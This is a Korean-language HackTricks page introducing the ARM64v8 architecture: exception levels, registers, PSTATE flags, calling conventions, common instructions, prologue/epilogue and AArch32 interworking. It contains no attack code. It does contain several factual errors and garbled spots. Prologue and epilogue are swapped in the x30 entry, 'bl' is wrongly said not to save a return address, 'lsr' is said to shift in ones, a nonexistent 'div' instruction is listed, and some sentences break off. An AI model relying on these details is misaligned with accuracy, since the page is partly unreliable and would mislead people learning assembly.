# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>ARM64v8 소개

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**예외 수준(EL) - ARM64v8**

Armv8 아키텍처에서 예외 수준(Exception Level, EL)은 권한과 실행 환경을 정의합니다. 아키텍처에는 EL0부터 EL3까지 네 가지 수준이 정의되어 있지만, 특정 시스템이 일반적인 예에서 설명하는 방식대로 모든 수준을 사용할 필요는 없습니다. <sup>[[5]](#references)</sup>

1. **EL0 - 사용자 모드**:
   - 가장 낮은 권한 수준으로, 일반 애플리케이션 코드를 실행하는 데 사용됩니다.
   - EL0에서 실행되는 애플리케이션은 서로 간에, 그리고 시스템 소프트웨어와 격리되어 보안과 안정성이 향상됩니다.
2. **EL1 - 운영 체제 커널 모드**:
   - 대부분의 운영 체제 커널은 이 수준에서 실행됩니다.
   - EL1은 EL0보다 권한이 높고 시스템 리소스에 접근할 수 있지만, 시스템 무결성을 보장하기 위해 일부 제한이 적용됩니다. SVC 명령을 사용하면 EL0에서 EL1로 전환됩니다.
3. **EL2 - 하이퍼바이저 모드**:
   - 이 수준은 가상화에 사용됩니다. EL2에서 실행되는 하이퍼바이저는 동일한 물리 하드웨어에서 실행되는 여러 운영 체제(각각 자체 EL1에서 실행)를 관리할 수 있습니다.
   - EL2는 가상화된 환경을 격리하고 제어하는 기능을 제공합니다.
   - 따라서 Parallels와 같은 가상 머신 애플리케이션은 `hypervisor.framework`를 사용해 EL2와 상호작용하고 커널 확장 프로그램 없이 가상 머신을 실행할 수 있습니다.
   - EL1에서 EL2로 전환할 때는 `HVC` 명령을 사용합니다.
4. **EL3 - 보안 모니터 모드**:
   - 가장 높은 권한 수준으로, 보안 부팅과 신뢰 실행 환경에 자주 사용됩니다.
   - EL3는 보안 상태와 비보안 상태 간의 접근을 관리하고 제어할 수 있습니다(예: 보안 부팅, 신뢰 운영 체제 등).
   - 해당 인터페이스가 구현된 경우, 소프트웨어는 `SMC`(Secure Monitor Call) 명령을 사용해 보안 모니터로의 전환을 요청합니다.
   - 과거 Apple 보안 자료에서는 권한이 높은 모니터 수준의 보호 조치와 함께 **커널 패치 보호(KPP)** 를 자주 다뤘습니다. 이는 유용한 역사적 맥락이지만, Apple이 더는 EL3를 사용하지 않는다거나 모든 Apple 플랫폼이 EL3에서 KPP를 구현한다는 식의 포괄적인 주장은 세대가 달라지면 그대로 적용할 수 없습니다. 현재 Apple 문서에서는 대신 커널 무결성 보호, 시스템 코프로세서 무결성 보호, SPTM, TXM과 같은 보호 기능을 설명합니다. 분석 대상 SoC와 OS 버전을 확인하세요. <sup>[[6]](#references)</sup>

이러한 수준을 사용하면 사용자 애플리케이션부터 권한이 가장 높은 시스템 소프트웨어까지 시스템의 여러 측면을 구조적이고 안전하게 관리할 수 있습니다. ARMv8의 권한 수준 설계는 시스템 구성 요소를 효과적으로 격리해 시스템의 보안과 견고성을 높이는 데 도움이 됩니다.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**레지스터(ARM64v8)**

ARM64에는 **범용 레지스터 31개**가 있으며, `x0`부터 `x30`까지 레이블이 지정되어 있습니다. 각 레지스터에는 **64비트** (8바이트) 값을 저장할 수 있습니다. 32비트 연산에서는 같은 레지스터를 `w0`부터 `w30`까지로 참조합니다. <sup>[[5]](#references)</sup>

1. **`x0`** 부터 **`x7`** 까지 - 일반적으로 스크래치 레지스터와 서브루틴에 매개변수를 전달하는 용도로 사용됩니다.
   - **`x0`** 에는 함수의 반환 데이터도 담깁니다.
2. **`x8`** - Linux 커널에서 `x8`은 `svc` 명령의 시스템 호출 번호로 사용됩니다. **macOS에서는 x16이 사용됩니다!**
3. **`x9`** 부터 **`x15`** 까지 - 추가 임시 레지스터로, 주로 지역 변수에 사용됩니다.
4. **`x16`** 및 **`x17`** - **프로시저 내 호출 레지스터**. 즉시 값에 사용되는 임시 레지스터입니다. 간접 함수 호출 및 PLT(프로시저 연결 테이블) 스텁에도 사용됩니다.
   - **`x16`** 은 **macOS**에서 **`svc`** 명령의 **시스템 호출 번호**로 사용됩니다.
5. **`x18`** - **플랫폼 레지스터**. 범용 레지스터로 사용할 수 있지만, 일부 플랫폼에서는 플랫폼별 용도로 예약되어 있습니다. 예를 들어 Windows에서는 현재 스레드 환경 블록을 가리키고, Linux 커널에서는 현재 **실행 중인 태스크 구조체**를 가리킵니다.
6. **`x19`** 부터 **`x28`** 까지 - 호출 수신자가 보존해야 하는 레지스터입니다. 함수는 호출자를 위해 이 레지스터들의 값을 보존해야 하므로 스택에 저장한 뒤 호출자에게 돌아가기 전에 복구합니다.
7. **`x29`** - 스택 프레임을 추적하는 **프레임 포인터** . 함수가 호출되어 새 스택 프레임이 만들어지면 **`x29`** 레지스터가 **스택에 저장되고** , 프레임 포인터의 **새** 주소는 (**`sp`** 주소)는 **이 레지스터에 저장됩니다**.
   - 이 레지스터는 **범용 레지스터**로도 사용할 수 있지만, 일반적으로 **지역 변수**를 참조하는 데 사용됩니다.
8. **`x30`** 또는 **`lr`** - **링크 레지스터** . `BL`(링크를 사용하는 분기) 또는 `BLR`(레지스터를 사용해 링크하는 분기) 명령을 실행할 때 **반환 주소**를 담으며, 이 레지스터에 **`pc`** 값을 저장합니다.
   - 다른 레지스터처럼 사용할 수도 있습니다.
   - 현재 함수가 새 함수를 호출하여 `lr`을 덮어쓰게 되는 경우, 함수 시작 부분에서 이를 스택에 저장합니다. 이를 에필로그라고 합니다(`stp x29, x30 , [sp, #-48]; mov x29, sp` -> `fp`와 `lr`을 저장하고, 공간을 확보한 뒤 새 `fp`를 설정함). 함수 끝에서 이를 복구하며, 이를 프롤로그라고 합니다(`ldp x29, x30, [sp], #48; ret` -> `fp`와 `lr`을 복구하고 반환함).
9. **`sp`** - 스택의 최상단을 추적하는 데 사용되는 **스택 포인터**입니다.
   - **`sp`** 값은 항상 최소 **쿼드워드** **정렬**을 유지해야 하며, 그렇지 않으면 정렬 예외가 발생할 수 있습니다.
10. **`pc`** - 다음 명령을 가리키는 **프로그램 카운터**입니다. 이 레지스터는 예외 발생, 예외 반환 및 분기를 통해서만 갱신할 수 있습니다. 이 레지스터를 읽을 수 있는 일반 명령은 링크를 사용하는 분기 명령(BL, BLR)뿐이며, 이를 통해 **`pc`** 주소를 **`lr`** (링크 레지스터)에 저장합니다.
11. **`xzr`** - **제로 레지스터**. **32**비트 레지스터 형식에서는 **`wzr`** 이라고도 합니다. 0 값을 쉽게 얻거나(일반적인 연산) **`subs`** 를 사용해 비교를 수행할 때 사용할 수 있습니다. 예를 들어 **`subs XZR, Xn, #10`** 은 결과 데이터를 어디에도 저장하지 않습니다(**`xzr`** 에 저장).

**`Wn`** 레지스터는 **`Xn`** 레지스터의 **32비트** 버전입니다.

> [!TIP]
> X0~X18 레지스터는 휘발성입니다. 즉, 함수 호출이나 인터럽트에 의해 값이 변경될 수 있습니다. 반면 X19~X28 레지스터는 비휘발성이므로 함수 호출이 이루어져도 값을 보존해야 합니다(“호출된 함수가 보존”).

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>SIMD 및 부동 소수점 레지스터

또한 최적화된 단일 명령어 다중 데이터(SIMD) 연산과 부동 소수점 산술에 사용할 수 있는 **128비트 길이의 레지스터 32개**가 더 있습니다. 이를 Vn 레지스터라고 합니다. 또한 **64**비트, **32**비트, **16**비트 및 **8**비트로도 동작하며, 이때는 각각 **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** , **`Bn`** 이라고 합니다.

### <span class="translation-source-anchor" id="system-registers"></span>시스템 레지스터

**수백 개의 시스템 레지스터**는 특수 목적 레지스터(SPR)라고도 하며, **프로세서**의 동작을 **모니터링**하고 **제어**하는 데 사용됩니다.\
전용 특수 명령어인 **`mrs`** 와 **`msr`** 를 사용해야만 읽거나 설정할 수 있습니다.

리버스 엔지니어링에서 특수 레지스터 **`TPIDR_EL0`** 및 **`TPIDDR_EL0`** 를 흔히 볼 수 있습니다. `EL0` 접미사는 레지스터에 접근할 수 있는 **최소 예외 수준**을 나타냅니다(이 경우 EL0는 일반 프로그램이 실행되는 보통의 예외(권한) 수준입니다).\
이 레지스터는 메모리의 **스레드 로컬 저장소 영역 기본 주소**를 저장하는 데 자주 사용됩니다. 일반적으로 첫 번째 레지스터는 EL0에서 실행되는 프로그램이 읽고 쓸 수 있지만, 두 번째 레지스터는 EL0에서 읽고 EL1(예: 커널)에서 쓸 수 있습니다.

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE**에는 프로세서 상태 필드가 들어 있습니다. 예외가 발생하면 관련 상태가 **`SPSR_ELx`** 에 저장됩니다. 여기서 `x`는 예외를 처리하는 예외 수준을 나타내며, 이를 통해 복귀할 때 상태를 복원할 수 있습니다.\
접근 가능한 필드는 다음과 같습니다.

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- 조건 플래그 **`N`**, **`Z`**, **`C`** 및 **`V`** :
  - **`N`** 은 연산 결과가 음수임을 의미합니다.
  - **`Z`** 는 연산 결과가 0임을 의미합니다.
  - **`C`** 는 연산에서 캐리가 발생했음을 의미합니다.
  - **`V`** 는 연산에서 부호 있는 오버플로가 발생했음을 의미합니다:
    - 양수 두 개의 합이 음수가 됩니다.
    - 음수 두 개의 합이 양수가 됩니다.
    - 뺄셈에서 큰 음수를 작은 양수에서 빼거나(또는 그 반대의 경우), 결과가 주어진 비트 크기의 범위 내에서 표현될 수 없을 때 발생합니다.
    - 당연히 프로세서는 연산이 부호 있는 연산인지 알 수 없으므로, 연산 중 C와 V를 확인하고 부호 있는 연산인지 부호 없는 연산인지에 따라 캐리 발생 여부를 표시합니다.

> [!WARNING]
> 모든 명령어가 이 플래그를 갱신하는 것은 아닙니다. **`CMP`** 나 **`TST`** 같은 명령어는 갱신하며, 다른 명령어 중 **`ADDS`** 처럼 s 접미사가 붙은 명령어도 갱신합니다.

- 현재 **레지스터 너비(`nRW`) 플래그**: 플래그 값이 0이면 재개 후 프로그램은 AArch64 실행 상태에서 실행됩니다.
- 현재 **예외 수준** (**`EL`**): EL0에서 실행되는 일반 프로그램의 값은 0입니다.
- **단일 스텝** 플래그(**`SS`**): 디버거는 예외를 통해 **`SPSR_ELx`** 내부의 SS 플래그를 1로 설정하여 단일 스텝 실행을 수행합니다. 프로그램은 한 단계 실행한 뒤 단일 스텝 예외를 발생시킵니다.
- **잘못된 예외** 상태 플래그(**`IL`**): 권한 있는 소프트웨어가 유효하지 않은 예외 수준 전환을 수행했음을 표시하는 데 사용됩니다. 이 플래그가 1로 설정되면 프로세서는 잘못된 상태 예외를 발생시킵니다.
- **`DAIF`** 플래그: 이 플래그를 사용하면 권한 있는 프로그램이 특정 외부 예외를 선택적으로 마스킹할 수 있습니다.
  - **`A`** 가 1이면 **비동기 중단**이 발생합니다. **`I`** 는 외부 하드웨어 **인터럽트 요청** (IRQ)에 응답하도록 설정합니다. F는 **고속 인터럽트 요청** (FIR)과 관련이 있습니다.
- **스택 포인터 선택** 플래그(**`SPS`**): EL1 이상에서 실행되는 권한 있는 프로그램은 자체 스택 포인터 레지스터와 사용자 모델의 스택 포인터 레지스터(예: `SP_EL1`과 `EL0`) 중에서 사용할 것을 전환할 수 있습니다. 이 전환은 **`SPSel`** 특수 레지스터에 값을 기록하여 수행합니다. EL0에서는 이 작업을 수행할 수 없습니다.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**호출 규약(ARM64v8)**

ARM64 호출 규약에 따르면 함수의 **첫 8개 매개변수**는 **`x0`부터 `x7`** 까지의 레지스터로 전달됩니다. **그 이후의** 매개변수는 **스택**으로 전달됩니다. **반환** 값은 **`x0`** 레지스터로 전달되며, **값이 128비트인 경우**에는 **`x1`** 도 사용됩니다. **`x19`** 부터 **`x30`** 까지의 레지스터와 **`sp`** 레지스터는 함수 호출 전후에 **보존**되어야 합니다.

어셈블리에서 함수를 읽을 때는 **함수 프롤로그와 에필로그**를 찾아보세요. **프롤로그**에는 일반적으로 **프레임 포인터(`x29`) 저장**, **설정**하고 **새 프레임 포인터**를 세우며, **스택 공간을 할당**합니다. **에필로그**에는 일반적으로 **저장된 프레임 포인터 복원**과 함수에서 **복귀**하는 과정이 포함됩니다.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swift의 호출 규약

Swift에는 자체 **호출 규약**이 있으며, [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)에서 확인할 수 있습니다.

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**일반적인 명령어(ARM64v8)**

ARM64 명령어는 일반적으로 **`opcode dst, src1, src2`** 형식을 가지며, 여기서 **`opcode`** 는 수행할 **연산** (예: `add`, `sub`, `mov` 등)이고, **`dst`** 는 결과가 저장될 **대상** 레지스터이며, **`src1`** 과 **`src2`** 는 **소스** 레지스터입니다. 소스 레지스터 대신 즉시값을 사용할 수도 있습니다.

- **`mov`**: 한 **레지스터**에서 다른 레지스터로 값을 **이동**합니다.
  - 예: `mov x0, x1` — `x1`의 값을 `x0`로 이동합니다.
- **`ldr`**: **메모리**에서 값을 **레지스터**로 **로드**합니다.
  - 예: `ldr x0, [x1]` — `x1`이 가리키는 메모리 위치의 값을 `x0`로 로드합니다.
  - **오프셋 모드**: 원본 포인터에 적용되는 오프셋을 지정합니다. 예:
    - `ldr x2, [x1, #8]`, 이 명령은 x1 + 8에 있는 값을 x2로 로드합니다.
    - `ldr x2, [x0, x1, lsl #2]`, 이 명령은 배열 x0의 위치 x1(인덱스) \* 4에 있는 항목을 x2로 로드합니다.
  - **프리 인덱스 모드**: 원본에 계산을 적용하고, 그 결과를 가져온 다음 새 원본을 원본에 저장합니다.
    - `ldr x2, [x1, #8]!`, `x1 + 8`을 `x2`로 로드하고, `x1 + 8`의 결과를 x1에 저장합니다.
    - `str lr, [sp, #-4]!`, 링크 레지스터를 sp에 저장하고 sp 레지스터를 갱신합니다.
  - **포스트 인덱스 모드**: 앞의 모드와 비슷하지만, 먼저 메모리 주소에 접근한 뒤 오프셋을 계산하고 저장합니다.
    - `ldr x0, [x1], #8`, `x1`을 `x0`로 로드하고 x1을 `x1 + 8`로 갱신합니다.
  - **PC 상대 주소 지정**: 이 경우 로드할 주소는 PC 레지스터를 기준으로 계산됩니다.
    - `ldr x1, =_start`, 이 명령은 현재 PC를 기준으로 `_start` 심볼이 시작하는 주소를 x1에 로드합니다.
- **`str`**: **레지스터**의 값을 **메모리**에 **저장**합니다.
  - 예: `str x0, [x1]` — `x0`의 값을 `x1`이 가리키는 메모리 위치에 저장합니다.
- **`ldp`**: **레지스터 쌍 로드**. 이 명령어는 **연속된 메모리** 위치에서 **두 레지스터를 로드**합니다. 메모리 주소는 일반적으로 다른 레지스터의 값에 오프셋을 더해 구성됩니다.
  - 예: `ldp x0, x1, [x2]` — `x2` 및 `x2 + 8`의 메모리 위치에서 각각 `x0`과 `x1`을 로드합니다.
- **`stp`**: **레지스터 쌍 저장**. 이 명령어는 **두 레지스터를** **연속된 메모리** 위치에 저장합니다. 메모리 주소는 일반적으로 다른 레지스터의 값에 오프셋을 더해 구성됩니다.
  - 예: `stp x0, x1, [sp]` — `x0`과 `x1`을 각각 `sp`와 `sp + 8` 위치의 메모리에 저장합니다.
  - `stp x0, x1, [sp, #16]!` — `x0`과 `x1`을 각각 `sp+16`과 `sp + 24` 위치의 메모리에 저장하고, `sp`를 `sp+16`으로 업데이트합니다.
- **`add`**: 두 레지스터의 값을 **더해** 결과를 레지스터에 저장합니다.
  - 구문: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> 대상
    - Xn2 -> 피연산자 1
    - Xn3 | #imm -> 피연산자 2(레지스터 또는 즉시값)
    - \[shift #N | RRX] -> 시프트를 수행하거나 RRX를 호출합니다.
  - 예: `add x0, x1, x2` — `x1`과 `x2`의 값을 더해 결과를 `x0`에 저장합니다.
  - `add x5, x5, #1, lsl #12` — 이는 4096(1을 12번 시프트한 값)과 같습니다 -> 1 0000 0000 0000 0000
  - **`adds`** `add`를 수행하고 플래그를 업데이트합니다.
- **`sub`**: 두 레지스터의 값을 **빼서** 결과를 레지스터에 저장합니다.
  - **`add`** 의 **구문**을 확인하세요.
  - 예: `sub x0, x1, x2` — `x1`에서 `x2`의 값을 빼고 결과를 `x0`에 저장합니다.
  - **`subs`** sub와 같지만 플래그를 업데이트합니다.
- **`mul`**: **두 레지스터**의 값을 **곱해** 결과를 레지스터에 저장합니다.
  - 예: `mul x0, x1, x2` — `x1`과 `x2`의 값을 곱해 결과를 `x0`에 저장합니다.
- **`div`**: 한 레지스터의 값을 다른 레지스터의 값으로 **나누고** 결과를 레지스터에 저장합니다.
  - 예: `div x0, x1, x2` — `x1`의 값을 `x2`로 나누고 결과를 `x0`에 저장합니다.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **논리적 왼쪽 시프트**: 끝에 0을 더해 다른 비트를 앞으로 이동합니다(2를 n번 곱함).
  - **논리적 오른쪽 시프트**: 앞에 1을 더해 다른 비트를 뒤로 이동합니다(부호 없는 수에서 2로 n번 나눔).
  - **산술적 오른쪽 시프트**: **`lsr`** 과 비슷하지만 최상위 비트가 1일 때 0 대신 **1을 추가합니다** (부호 있는 수에서 2로 n번 나눔).
  - **오른쪽 회전**: **`lsr`** 과 비슷하지만 오른쪽에서 밀려난 비트를 왼쪽에 붙입니다.
  - **확장 오른쪽 회전**: **`ror`** 과 비슷하지만 캐리 플래그를 ‘최상위 비트’로 사용합니다. 따라서 캐리 플래그는 31번 비트로 이동하고, 밀려난 비트는 캐리 플래그로 이동합니다.
- **`bfm`**: **비트 필드 이동**. 이 연산은 **비트 `0...n`을 복사해** 값에서 가져와 **`m..m+n`** 위치에 배치합니다. **`#s`** 는 **가장 왼쪽 비트** 위치를 지정하고, **`#r`** 은 **오른쪽 회전량**을 지정합니다.
  - 비트 필드 이동: `BFM Xd, Xn, #r`
  - 부호 있는 비트 필드 이동: `SBFM Xd, Xn, #r, #s`
  - 부호 없는 비트 필드 이동: `UBFM Xd, Xn, #r, #s`
- **비트 필드 추출 및 삽입:** 레지스터에서 비트 필드를 복사해 다른 레지스터로 옮깁니다.
  - **`BFI X1, X2, #3, #4`** X2에서 4비트를 가져와 X1의 3번째 비트부터 삽입합니다.
  - **`BFXIL X1, X2, #3, #4`** X2의 3번째 비트부터 4비트를 추출해 X1에 복사합니다.
  - **`SBFIZ X1, X2, #3, #4`** X2의 4비트를 부호 확장해 비트 위치 3부터 X1에 삽입하고, 오른쪽 비트는 0으로 채웁니다.
  - **`SBFX X1, X2, #3, #4`** X2의 비트 3부터 4비트를 추출하고 부호 확장한 결과를 X1에 저장합니다.
  - **`UBFIZ X1, X2, #3, #4`** X2의 4비트를 0으로 확장해 비트 위치 3부터 X1에 삽입하고, 오른쪽 비트는 0으로 채웁니다.
  - **`UBFX X1, X2, #3, #4`** X2의 비트 3부터 4비트를 추출해 0으로 확장한 결과를 X1에 저장합니다.
- **X로 부호 확장:** 값의 부호를 확장하거나(부호 없는 버전에서는 0만 추가하여) 해당 값으로 연산을 수행할 수 있게 합니다:
  - **`SXTB X1, W2`** 바이트의 부호를 **W2에서 X1로** 확장하여 64비트를 채웁니다(`W2`는 `X2`의 절반입니다).
  - **`SXTH X1, W2`** 16비트 숫자의 부호를 **W2에서 X1로** 확장하여 64비트를 채웁니다.
  - **`SXTW X1, W2`** 바이트의 부호를 **W2에서 X1로** 확장하여 64비트를 채웁니다.
  - **`UXTB X1, W2`** 바이트에 0을 추가하여(부호 없는 값) **W2에서 X1로** 확장해 64비트를 채웁니다.
- **`extr`:** 지정한 **연결된 레지스터 쌍**에서 비트를 추출합니다.
  - 예: `EXTR W3, W2, W1, #3`은 **W1+W2를 연결한 뒤** **W2의 비트 3부터 W1의 비트 3까지** 가져와 W3에 저장합니다.
- **`cmp`**: 두 레지스터를 **비교**하고 조건 플래그를 설정합니다. 이는 대상 레지스터를 제로 레지스터로 설정하는 **`subs`의 별칭**입니다. `m == n`인지 알아볼 때 유용합니다.
  - **`subs`와 같은 구문을** 지원합니다.
  - 예: `cmp x0, x1` — `x0`과 `x1`의 값을 비교하고 그에 따라 조건 플래그를 설정합니다.
- **`cmn`**: **음수 피연산자 비교** . 이 경우 **`adds`의 별칭**이며 같은 구문을 지원합니다. `m == -n`인지 확인할 때 유용합니다.
- **`ccmp`**: 조건부 비교입니다. 이전 비교가 참인 경우에만 수행되며, 구체적으로 nzcv 비트를 설정하는 비교입니다.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> x1 != x2이고 x3 < x4이면 func으로 분기
    - **`ccmp`** 는 **이전의 `cmp`가 `NE`** 일 때만 실행되기 때문입니다. 그렇지 않으면 비트 `nzcv`가 0으로 설정되며(`blt` 비교 조건을 충족하지 않음) 분기하지 않습니다.
    - `ccmn`으로도 사용할 수 있습니다(`cmp`와 `cmn`의 관계처럼, 동일하지만 음수 연산을 수행합니다).
- **`tst`**: 비교 대상 값 중 둘 다 1인 값이 있는지 확인합니다(결과를 저장하지 않는 ANDS처럼 동작합니다). 레지스터의 값을 확인하고, 해당 값이 가리키는 레지스터 비트 중 1인 비트가 있는지 검사할 때 유용합니다.
  - 예: `tst X1, #7` X1의 하위 3비트 중 1인 비트가 있는지 확인합니다.
- **`teq`**: 결과를 버리는 XOR 연산
- **`b`**: 무조건 분기
  - 예: `b myFunction`
  - 이 명령은 링크 레지스터에 반환 주소를 저장하지 않으므로, 복귀해야 하는 서브루틴 호출에는 적합하지 않습니다.
- **`bl`**: 링크를 사용하는 **분기**로, **서브루틴**을 **호출**하는 데 사용합니다. **반환 주소를 `x30`에 저장합니다**.
  - 예: `bl myFunction` — 함수 `myFunction`을 호출하고 반환 주소를 `x30`에 저장합니다.
  - 이 명령은 링크 레지스터에 반환 주소를 저장하지 않으므로, 복귀해야 하는 서브루틴 호출에는 적합하지 않습니다.
- **`blr`**: 레지스터로 링크하는 **분기**로, 대상이 **지정된** **서브루틴**을 **호출**하는 데 사용합니다. **레지스터**입니다. 반환 주소를 `x30`에 저장합니다. (이는
  - 예: `blr x1` — `x1`에 주소가 들어 있는 함수를 호출하고 반환 주소를 `x30`에 저장합니다.
- **`ret`**: **서브루틴**에서 **복귀**합니다. 일반적으로 **`x30`** 의 주소를 사용합니다.
  - 예: `ret` — `x30`에 있는 반환 주소를 사용해 현재 서브루틴에서 복귀합니다.
- **`b.<cond>`**: 조건부 분기
  - **`b.eq`**: **같으면 분기**합니다. 이전 `cmp` 명령을 기준으로 합니다.
    - 예: `b.eq label` — 이전 `cmp` 명령에서 두 값이 같다고 판단되면 `label`로 분기합니다.
  - **`b.ne`**: **같지 않으면 분기**합니다. 이 명령은 조건 플래그(이전 비교 명령에서 설정됨)를 확인하고, 비교한 값이 같지 않으면 레이블이나 주소로 분기합니다.
    - 예: `cmp x0, x1` 명령 다음에 `b.ne label`을 실행하면, `x0`과 `x1`의 값이 같지 않을 때 `label`로 분기합니다.
- **`cbz`**: **0과 비교 후 분기**. 이 명령어는 레지스터를 0과 비교하고, 값이 같으면 레이블이나 주소로 분기합니다.
  - 예: `cbz x0, label` — `x0`의 값이 0이면 `label`로 이동합니다.
- **`cbnz`**: **0이 아닌 값과 비교 후 분기**. 이 명령어는 레지스터를 0과 비교하고, 값이 같지 않으면 레이블이나 주소로 분기합니다.
  - 예: `cbnz x0, label` — `x0`의 값이 0이 아니면 `label`로 이동합니다.
- **`tbnz`**: 비트를 테스트하고 0이 아니면 분기
  - 예: `tbnz x0, #8, label`
- **`tbz`**: 비트를 테스트하고 0이면 분기
  - 예: `tbz x0, #8, label`
- **조건부 선택 연산**: 조건 비트에 따라 동작이 달라지는 연산입니다.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> 참이면 X0 = X1, 거짓이면 X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> 참이면 Xd = Xn, 거짓이면 Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> 참이면 Xd = Xn + 1, 거짓이면 Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> 참이면 Xd = Xn, 거짓이면 Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> 참이면 Xd = NOT(Xn), 거짓이면 Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> 참이면 Xd = Xn, 거짓이면 Xd = - Xm
  - `cneg Xd, Xn, cond` -> 참이면 Xd = - Xn, 거짓이면 Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> 참이면 Xd = 1, 거짓이면 Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> 참이면 Xd = \<all 1>, 거짓이면 Xd = 0
- **`adrp`**: **심볼의 페이지 주소**를 계산해 레지스터에 저장합니다.
  - 예: `adrp x0, symbol` — `symbol`의 페이지 주소를 계산해 `x0`에 저장합니다.
- **`ldrsw`**: 메모리에서 부호 있는 **32비트** 값을 **로드**하고 **64비트로 부호 확장**합니다. 일반적인 SWITCH 사례에 사용됩니다.
  - 예: `ldrsw x0, [x1]` — `x1`이 가리키는 메모리 위치에서 부호 있는 32비트 값을 로드해 64비트로 부호 확장한 다음 `x0`에 저장합니다.
- **`stur`**: 다른 레지스터의 오프셋을 사용해 **레지스터 값을 메모리 위치에 저장**합니다.
  - 예: `stur x0, [x1, #4]` — `x0`의 값을 `x1`에 현재 들어 있는 주소보다 4바이트 큰 메모리 주소에 저장합니다.
- **`svc`** : **시스템 호출**을 수행합니다. 이는 "Supervisor Call"의 약자입니다. 프로세서가 이 명령을 실행하면 **사용자 모드에서 커널 모드로 전환**하고, **커널의 시스템 호출 처리** 코드가 있는 메모리의 특정 위치로 이동합니다.

  - Example:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**함수 프롤로그**

1. **링크 레지스터와 프레임 포인터를 스택에 저장**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **새 프레임 포인터 설정**: `mov x29, sp` (현재 함수의 새 프레임 포인터를 설정합니다)
3. **스택에 지역 변수용 공간 할당** (필요한 경우): `sub sp, sp, <size>` (`<size>`는 필요한 바이트 수입니다)

### <span class="translation-source-anchor" id="function-epilogue"></span>**함수 에필로그**

1. **지역 변수 할당 해제(할당한 경우)**: `add sp, sp, <size>`
2. **링크 레지스터와 프레임 포인터 복원**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **반환**: `ret` (링크 레지스터의 주소를 사용해 호출한 쪽으로 제어를 반환합니다)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>ARM의 일반적인 메모리 보호

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>AARCH32 실행 상태

Armv8-A는 32비트 프로그램의 실행을 지원합니다. **AArch32**는 **두 가지 명령어 집합** 중 하나에서 실행될 수 있습니다: **`A32`** 와 **`T32`** , 그리고 **`interworking`** 을 통해 둘 사이를 전환할 수 있습니다.\
**특권 모드의** 64비트 프로그램은 더 낮은 권한의 32비트 프로그램으로 예외 수준을 전환하여 **32비트 프로그램의 실행을** 예약할 수 있습니다.\
64비트에서 32비트로 전환할 때 예외 수준이 낮아진다는 점에 유의하세요(예를 들어 EL1의 64비트 프로그램이 EL0의 프로그램을 실행하는 경우). `AArch32` 프로세스 스레드를 실행할 준비가 되면 특수 레지스터 **`SPSR_ELx`** 의 **비트 4를** **1로** 설정하고 나머지 `SPSR_ELx`에는 **`AArch32`** 프로그램의 CPSR이 저장됩니다. 그런 다음 특권 프로세스가 **`ERET`** 명령어를 호출하면 프로세서는 **`AArch32`** 로 전환하며, CPSR에 따라 A32 또는 T32로 진입합니다.

**`interworking`** 은 CPSR의 J 및 T 비트를 사용해 이루어집니다. `J=0` 및 `T=0` 은 **`A32`** 를 의미하고, `J=0` 및 `T=1`은 **T32**를 의미합니다. 즉, 명령어 집합이 T32임을 나타내기 위해 **최하위 비트를 1로 설정**합니다.\
이는 **인터워킹 분기 명령어**를 실행할 때 설정되지만, PC를 목적지 레지스터로 설정하는 다른 명령어를 사용해 직접 설정할 수도 있습니다. 예:

또 다른 예:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>레지스터

32비트 레지스터는 16개(r0-r15)입니다. **r0부터 r14까지**는 **모든 연산**에 사용할 수 있지만, 일부 레지스터는 일반적으로 다음과 같이 예약되어 있습니다.

- **`r15`**: 프로그램 카운터(항상). 다음 명령어의 주소를 담습니다. A32에서는 현재 주소 + 8, T32에서는 현재 주소 + 4입니다.
- **`r11`**: 프레임 포인터
- **`r12`**: 프로시저 내 호출 레지스터
- **`r13`**: 스택 포인터(스택은 항상 16바이트 정렬됨에 유의)
- **`r14`**: 링크 레지스터

또한 레지스터는 **`banked registries`** 에 백업됩니다. 뱅크 레지스터는 레지스터 값을 저장하는 공간으로, 예외 처리 및 권한이 필요한 작업에서 **빠른 컨텍스트 전환**을 수행해 매번 레지스터를 수동으로 저장하고 복원할 필요를 없애 줍니다.\
